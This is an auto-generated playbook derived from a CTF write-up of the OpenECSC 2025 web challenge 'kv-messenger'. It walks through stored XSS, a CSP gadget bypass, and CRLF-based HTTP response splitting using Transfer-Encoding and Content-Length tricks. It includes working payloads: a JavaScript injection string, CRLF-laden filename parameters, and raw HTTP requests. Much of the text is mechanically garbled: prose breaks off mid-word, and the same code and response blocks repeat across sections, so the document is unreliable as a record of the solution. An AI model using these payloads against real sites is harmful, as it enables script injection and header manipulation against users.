# kv-messenger

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7FE7C79A10ECB5D6`
> Repository: siunam321/CTF-Writeups
> Original path: openECSC-2025/web/kv-messenger/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/openECSC-2025/web/kv-messenger/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** OpenECSC 2025
**Difficulty:** 

## Description

Author: @siunam (Me!) 22 solves / 423 points

## Concept

Author: @siunam (Me!) 22 solves / 423 points

## Objective

Reproduce the documented solution for kv-messenger and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Explore Functionalities
- Source Code Review
- Source Code Review (command 2)
- Stored XSS

## Tools

python, file, git, docker

## Phases

### analysis: Explore Functionalities

Index page: In this web application, we can create a new message, retrieve, view, and download different messages by UUID. Let's try to create a dummy message! Now that we have a new message with UUID ad06921a-aad5-4848-bc8c-899d8100c832, let's try to get the message: For viewing the message, when we provided a message UUID and clicked the "View message" button, it'll open a tab to path /download?uuid=&view=True: For downloading the message, we can provide a message UUID and the download filenam

Documented artifact:
Message (UUIDv4: ad06921a-aad5-4848-bc8c-899d8100c832)Hello World!

### exploitation: Source Code Review

In this challenge, we can download a file: In this web application, the web server is written in Python with library http.server. In src/app.py, this web server is served via class ThreadingHTTPServer with handler class MessageHandler: First off, where's the flag? What's our objective in this challenge? In src/app.py, we can see that the flag is in a random message: Which means, we need to somehow read the flag message. In class MessageHandler method _handleFlagMessage, it'll first check if the

```bash
┌[siunam@~/ctf/openECSC-2025/web/kv-messenger]-[2025/10/03|14:26:52(HKT)]
└> file kv-messenger.tar.gz
kv-messenger.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 30720
┌[siunam@~/ctf/openECSC-2025/web/kv-messenger]-[2025/10/03|14:26:53(HKT)]
└> tar -v --extract --file kv-messenger.tar.gz
kv-messenger/
kv-messenger/Dockerfile
kv-messenger/docker-compose.yaml
kv-messenger/src/
kv-messenger/src/static/
kv-messenger/src/static/css/
kv-messenger/src/static/css/main.css
kv-messenger/src/static/js/
kv-messenger/src/static/js/main.js
kv-messenger/src/bot.py
kv-messenger/src/app.py
kv-messenger/src/templates/
kv-messenger/src/templates/index.html
```

**Expected:** from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
[...]
class MessageHandler(BaseHTTPRequestHandler):
    [...]
def runServer(serverClass=ThreadingHTTPServer, handlerClass=MessageHandler, port=8000):
    serverAddress = ('0.0.0.0', port)
    httpd = serverClass(serverAddress, handlerClass)
    [...]
    httpd.serve_forever()

if __name__ == '__main__':
    runServer()
...
from os import getenv
[...]
FLAG_UUID = str(uuid4())
[...]
messageStore = dict()
messageStore[FLAG_UUID] = getenv('FLAG', '<REDACTED_FLAG>')
...
from http.cookies import SimpleCookie
[...]
import bot
[...]
class MessageHandler(BaseHTTPRequestHandler):
    [...]
    def _handleFlagMessage(self):
        [...]
        cookies = SimpleCookie()
        cookies.load(cookieHeader)
        secretCookie = cookies.get('secret')
        if not secretCookie or secretCookie.value != bot.SECRET:
            <REDACTED_SECRET> = json.dumps({ 'error': 'Incorrect secret value' })
            return self._sendResponse(HTTPStatus.BAD_REQUEST, responseBody, CONTENT_TYPE['json'])
        [...]
...
class MessageHandler(BaseHTTPRequestHandler):
    [...]
    def _handleFlagMessage(self):
        [...]
        responseB

### exploitation: Source Code Review (command 2)

In this challenge, we can download a file: In this web application, the web server is written in Python with library http.server. In src/app.py, this web server is served via class ThreadingHTTPServer with handler class MessageHandler: First off, where's the flag? What's our objective in this challenge? In src/app.py, we can see that the flag is in a random message: Which means, we need to somehow read the flag message. In class MessageHandler method _handleFlagMessage, it'll first check if the

```python
SECRET = <REDACTED_SECRET>'SECRET', token_hex(32))
FLAG_COOKIE = {
    'name': 'secret',
    'value': SECRET,
    'path': '/',
    'httpOnly': True
}
```

**Expected:** from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
[...]
class MessageHandler(BaseHTTPRequestHandler):
    [...]
def runServer(serverClass=ThreadingHTTPServer, handlerClass=MessageHandler, port=8000):
    serverAddress = ('0.0.0.0', port)
    httpd = serverClass(serverAddress, handlerClass)
    [...]
    httpd.serve_forever()

if __name__ == '__main__':
    runServer()
...
from os import getenv
[...]
FLAG_UUID = str(uuid4())
[...]
messageStore = dict()
messageStore[FLAG_UUID] = getenv('FLAG', '<REDACTED_FLAG>')
...
from http.cookies import SimpleCookie
[...]
import bot
[...]
class MessageHandler(BaseHTTPRequestHandler):
    [...]
    def _handleFlagMessage(self):
        [...]
        cookies = SimpleCookie()
        cookies.load(cookieHeader)
        secretCookie = cookies.get('secret')
        if not secretCookie or secretCookie.value != bot.SECRET:
            <REDACTED_SECRET> = json.dumps({ 'error': 'Incorrect secret value' })
            return self._sendResponse(HTTPStatus.BAD_REQUEST, responseBody, CONTENT_TYPE['json'])
        [...]
...
class MessageHandler(BaseHTTPRequestHandler):
    [...]
    def _handleFlagMessage(self):
        [...]
        responseB

### analysis: Stored XSS

Previously, we suspect that viewing messages could lead to stored XSS, because our messages don't seem to be escaped or sanitized. We can confirm our theory by reading method _handleViewMessage's logic. If we send a GET request with parameter view=True, it'll call that method: In that method, it'll first validate our provided message UUID via function isValidMessage: Which simply validates our UUID must be a valid UUIDv4 string, and the UUID cannot be the one in flag message: After the validatio

```python
def isValidMessage(uuid):
    if not uuid:
        return False
    if uuid not in messageStore:
        return False
    try:
        uuidObject = UUID(uuid)
    except:
        return False
    if uuidObject.version != 4:
        return False
    if uuid == FLAG_UUID:
        return False
    
    return True
```

**Expected:** class MessageHandler(BaseHTTPRequestHandler):
    [...]
    def do_GET(self):
        [...]
        query = urllib.parse.parse_qs(parsedPath.query)
        [...]
        if path in self._getEndpoints['download']:
            isViewMessage = True if query.get('view', [ None ])[0] == 'True' else False
            if isViewMessage:
                return self._handleViewMessage(query)
            [...]
...
class MessageHandler(BaseHTTPRequestHandler):
    [...]
    def _handleViewMessage(self, query):
        uuidParam = query.get('uuid', [ None ])[0]
        if not isValidMessage(uuidParam):
            responseBody = json.dumps({ 'error': 'No UUID is provided or message not found' })
            return self._sendResponse(HTTPStatus.BAD_REQUEST, responseBody, CONTENT_TYPE['json'])
        [...]
...
CONTENT_TYPE = {
    'html': 'text/html; charset=utf-8',
    'json': 'application/json',
    'javascript': 'application/javascript',
    'css': 'text/css'
}
[...]
class MessageHandler(BaseHTTPRequestHandler):
    [...]
    def _handleViewMessage(self, query):
        [...]
        return self._sendResponse(HTTPStatus.OK, generateHtmlMessage(uuidParam), CONTENT_TYPE['html'])
...
class Messa

### analysis: Stored XSS (command 2)

Previously, we suspect that viewing messages could lead to stored XSS, because our messages don't seem to be escaped or sanitized. We can confirm our theory by reading method _handleViewMessage's logic. If we send a GET request with parameter view=True, it'll call that method: In that method, it'll first validate our provided message UUID via function isValidMessage: Which simply validates our UUID must be a valid UUIDv4 string, and the UUID cannot be the one in flag message: After the validatio

```python
def generateHtmlMessage(uuid):
    return f'Message (UUIDv4: {uuid}){messageStore[uuid]}'
```

**Expected:** class MessageHandler(BaseHTTPRequestHandler):
    [...]
    def do_GET(self):
        [...]
        query = urllib.parse.parse_qs(parsedPath.query)
        [...]
        if path in self._getEndpoints['download']:
            isViewMessage = True if query.get('view', [ None ])[0] == 'True' else False
            if isViewMessage:
                return self._handleViewMessage(query)
            [...]
...
class MessageHandler(BaseHTTPRequestHandler):
    [...]
    def _handleViewMessage(self, query):
        uuidParam = query.get('uuid', [ None ])[0]
        if not isValidMessage(uuidParam):
            responseBody = json.dumps({ 'error': 'No UUID is provided or message not found' })
            return self._sendResponse(HTTPStatus.BAD_REQUEST, responseBody, CONTENT_TYPE['json'])
        [...]
...
CONTENT_TYPE = {
    'html': 'text/html; charset=utf-8',
    'json': 'application/json',
    'javascript': 'application/javascript',
    'css': 'text/css'
}
[...]
class MessageHandler(BaseHTTPRequestHandler):
    [...]
    def _handleViewMessage(self, query):
        [...]
        return self._sendResponse(HTTPStatus.OK, generateHtmlMessage(uuidParam), CONTENT_TYPE['html'])
...
class Messa

### exploitation: CSP Bypass

To bypass the script-src CSP directive, we can try to find a CSP gadget in the application. CSP gadget means it's a method to help you to bypass the CSP. Since the message will be formatted as the following, what happens if we inject some JavaScript code? Example: Formatted message: We can try the above method to bypass the CSP: Create message 1 (CSP gadget): Create message 2 (XSS payload): Unfortunately, the formatted message causes an invalid JavaScript syntax: Oh btw, this approach will have

```python
def generateHtmlMessage(uuid):
    return f'Message (UUIDv4: {uuid}){messageStore[uuid]}'
```

**Expected:** POST /message HTTP/1.1
Host: 6a508130-8c4a-4415-b18b-4819385ef2f7.openec.sc:31337
Content-Type: application/json
Content-Length: 28

{"value":";alert(origin)//"}
...
POST /message HTTP/1.1
Host: 6a508130-8c4a-4415-b18b-4819385ef2f7.openec.sc:31337
Content-Type: application/json
Content-Length: 97

{"value":"&view=True'>"}
...
The script from "[...]" was loaded even though its MIME type ("text/html") is not a valid JavaScript MIME type.
...
class MessageHandler(BaseHTTPRequestHandler):
    [...]
    def do_GET(self):
        [...]
        if path in self._getEndpoints['download']:
            [...]
            return self._handleDownloadMessage(query)

### exploitation: CSP Bypass (command 2)

To bypass the script-src CSP directive, we can try to find a CSP gadget in the application. CSP gadget means it's a method to help you to bypass the CSP. Since the message will be formatted as the following, what happens if we inject some JavaScript code? Example: Formatted message: We can try the above method to bypass the CSP: Create message 1 (CSP gadget): Create message 2 (XSS payload): Unfortunately, the formatted message causes an invalid JavaScript syntax: Oh btw, this approach will have

```javascript
;alert(origin)//
```

**Expected:** POST /message HTTP/1.1
Host: 6a508130-8c4a-4415-b18b-4819385ef2f7.openec.sc:31337
Content-Type: application/json
Content-Length: 28

{"value":";alert(origin)//"}
...
POST /message HTTP/1.1
Host: 6a508130-8c4a-4415-b18b-4819385ef2f7.openec.sc:31337
Content-Type: application/json
Content-Length: 97

{"value":"&view=True'>"}
...
The script from "[...]" was loaded even though its MIME type ("text/html") is not a valid JavaScript MIME type.
...
class MessageHandler(BaseHTTPRequestHandler):
    [...]
    def do_GET(self):
        [...]
        if path in self._getEndpoints['download']:
            [...]
            return self._handleDownloadMessage(query)

### exploitation: CSP Bypass (command 3)

To bypass the script-src CSP directive, we can try to find a CSP gadget in the application. CSP gadget means it's a method to help you to bypass the CSP. Since the message will be formatted as the following, what happens if we inject some JavaScript code? Example: Formatted message: We can try the above method to bypass the CSP: Create message 1 (CSP gadget): Create message 2 (XSS payload): Unfortunately, the formatted message causes an invalid JavaScript syntax: Oh btw, this approach will have

```javascript
Message (UUIDv4: 932db423-d50c-4b73-ab42-a2c2ba8b6c7a);alert(origin)//
```

**Expected:** POST /message HTTP/1.1
Host: 6a508130-8c4a-4415-b18b-4819385ef2f7.openec.sc:31337
Content-Type: application/json
Content-Length: 28

{"value":";alert(origin)//"}
...
POST /message HTTP/1.1
Host: 6a508130-8c4a-4415-b18b-4819385ef2f7.openec.sc:31337
Content-Type: application/json
Content-Length: 97

{"value":"&view=True'>"}
...
The script from "[...]" was loaded even though its MIME type ("text/html") is not a valid JavaScript MIME type.
...
class MessageHandler(BaseHTTPRequestHandler):
    [...]
    def do_GET(self):
        [...]
        if path in self._getEndpoints['download']:
            [...]
            return self._handleDownloadMessage(query)

### exploitation: CRLF Injection -> Response Splitting

In the handling method, we can see that an extra header Content-Disposition is passed to the headers keyword argument: In the value of that header, our filename GET parameter is directly concatenated to the filename parameter. In method _sendResponse, keyword argument headers is used to append extra headers into the response: Hmm... Since our filename parameter's value didn't get validated or sanitized, we can inject CRLF (Carriage Return (\r / %0d) Line Feed (\n / %0a)) characters! For example,

Documented artifact:
filename=anything"%0d%0aX-Foo:+bar

**Expected:** class MessageHandler(BaseHTTPRequestHandler):
    [...]
    def _handleDownloadMessage(self, query):
        uuidParam = query.get('uuid', [ None ])[0]
        filename = query.get('filename', [ '' ])[0].strip()
        [...]
        headers = [ { 'Content-Disposition': f'attachment; filename="{filename}.html"' } ]
        return self._sendResponse(HTTPStatus.OK, generateHtmlMessage(uuidParam), CONTENT_TYPE['html'], headers=headers)
...
class MessageHandler(BaseHTTPRequestHandler):
    [...]
    def _sendResponse(self, statusCode, responseBody, contentType, headers=list()):
        [...]
        if headers:
            for header in headers:
                for key, value in header.items():
                    self.send_header(key, value)
        [...]
...
HTTP/1.1 200 OK
Server: BaseHTTP/0.6 Python/3.13.7
Content-Type: text/html; charset=utf-8
Content-Length: 90
Content-Disposition: attachment; filename="anything"
X-Foo: bar.html"

[...]
...
anything"%0d%0a%0d%0aour+response+body+data+here
...
HTTP/1.1 200 OK
Server: BaseHTTP/0.6 Python/3.13.7
Content-Type: text/html; charset=utf-8
Content-Length: 90
Content-Disposition: attachment; filename="anything"

our response body data here

### analysis: Intended: `Transfer-Encoding` Trick in HTTP/1.1

One solution that might appear in your mind is to override the Content-Length response header: Response: Unfortunately, it won't work. In both Firefox and Chromium-based browsers, if there's a duplicated Content-Length response header, the browser will reject such response: Firefox: Chrome: However, if the original Content-Length is below of our injection point, we can push it into the response body data: Sadly, this wasn't our case. In this application, it's using HTTP/1.1 by setting attribute

Documented artifact:
filename=anything"%0d%0aContent-Length:+13%0d%0a%0d%0aalert(origin)

**Expected:** HTTP/1.1 200 OK
Server: BaseHTTP/0.6 Python/3.13.7
Content-Type: text/html; charset=utf-8
Content-Length: 90
Content-Disposition: attachment; filename="anything"
Content-Length: 13

alert(origin).html"

Message (UUIDv4: 62539c2f-92bd-48ae-a24f-2bc534c6ed22)foo
...
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 

Content-Length: response body data here
...
class MessageHandler(BaseHTTPRequestHandler):
    [...]
    protocol_version = 'HTTP/1.1'
...
HTTP/1.1 200 OK
Server: BaseHTTP/0.6 Python/3.13.7
Content-Type: text/html; charset=utf-8
Content-Length: 90
Content-Disposition: attachment; filename="anything"
Transfer-Encoding: chunked

d
alert(origin)
0

junk.html"

Message (UUIDv4: 62539c2f-92bd-48ae-a24f-2bc534c6ed22)foo
...
HTTP/1.1 200 OK
Server: BaseHTTP/0.6 Python/3.13.7
Content-Type: text/html; charset=utf-8
Content-Length: 13
Content-Disposition: attachment; filename="anything"

alert(origin)
...
POST /message HTTP/1.1
Host: localhost:8000
Referer: http://localhost:8000/
Content-Type: application/json
Content-Length: 20

{"value":"anything"

### analysis: Intended: `Transfer-Encoding` Trick in HTTP/1.1 (command 2)

One solution that might appear in your mind is to override the Content-Length response header: Response: Unfortunately, it won't work. In both Firefox and Chromium-based browsers, if there's a duplicated Content-Length response header, the browser will reject such response: Firefox: Chrome: However, if the original Content-Length is below of our injection point, we can push it into the response body data: Sadly, this wasn't our case. In this application, it's using HTTP/1.1 by setting attribute

Documented artifact:
filename=anything"%0d%0aTransfer-Encoding:+chunked%0d%0a%0d%0ad%0d%0aalert(origin)%0d%0a0%0d%0a%0d%0ajunk

**Expected:** HTTP/1.1 200 OK
Server: BaseHTTP/0.6 Python/3.13.7
Content-Type: text/html; charset=utf-8
Content-Length: 90
Content-Disposition: attachment; filename="anything"
Content-Length: 13

alert(origin).html"

Message (UUIDv4: 62539c2f-92bd-48ae-a24f-2bc534c6ed22)foo
...
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 

Content-Length: response body data here
...
class MessageHandler(BaseHTTPRequestHandler):
    [...]
    protocol_version = 'HTTP/1.1'
...
HTTP/1.1 200 OK
Server: BaseHTTP/0.6 Python/3.13.7
Content-Type: text/html; charset=utf-8
Content-Length: 90
Content-Disposition: attachment; filename="anything"
Transfer-Encoding: chunked

d
alert(origin)
0

junk.html"

Message (UUIDv4: 62539c2f-92bd-48ae-a24f-2bc534c6ed22)foo
...
HTTP/1.1 200 OK
Server: BaseHTTP/0.6 Python/3.13.7
Content-Type: text/html; charset=utf-8
Content-Length: 13
Content-Disposition: attachment; filename="anything"

alert(origin)
...
POST /message HTTP/1.1
Host: localhost:8000
Referer: http://localhost:8000/
Content-Type: application/json
Content-Length: 20

{"value":"anything"

### analysis: Unintended: Fixed `Content-Length` Value

You might notice that when we do response splitting, the Content-Length response header's value didn't change: Response: Response: This is because the response Content-Length header's value is calculated based on the message length: Therefore, we can simply bypass the invalid JavaScript syntax by appending junk texts, so that the length of the injected message body is greater than the fixed Content-Length value: Side note: This one is also another cool CSP gadget if you can do response splitting

Documented artifact:
filename=anything"%0d%0a%0d%0aalert(origin)

**Expected:** HTTP/1.1 200 OK
Server: BaseHTTP/0.6 Python/3.13.7
Content-Type: text/html; charset=utf-8
Content-Length: 90
Content-Disposition: attachment; filename="anything"

alert(origin).html"

Message (UUIDv4: 62539c2f-92bd-48ae-a24f-2bc534c6ed22)foo
...
HTTP/1.1 200 OK
Server: BaseHTTP/0.6 Python/3.13.7
Content-Type: text/html; charset=utf-8
Content-Length: 90
Content-Disposition: attachment; filename="anything"

alert(origin);//hello??.html"

Message (UUIDv4: 62539c2f-92bd-48ae-a24f-2bc534c6ed22)foo
...
class MessageHandler(BaseHTTPRequestHandler):
    [...]
    def _handleDownloadMessage(self, query):
        [...]
        return self._sendResponse(HTTPStatus.OK, generateHtmlMessage(uuidParam), CONTENT_TYPE['html'], headers=headers)
...
class MessageHandler(BaseHTTPRequestHandler):
    [...]
    def _sendResponse(self, statusCode, responseBody, contentType, headers=list()):
        responseBody = responseBody.encode()
        [...]
        self.send_header('Content-Length', str(len(responseBody)))

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `openECSC-2025/web/kv-messenger/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/openECSC-2025/web/kv-messenger/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
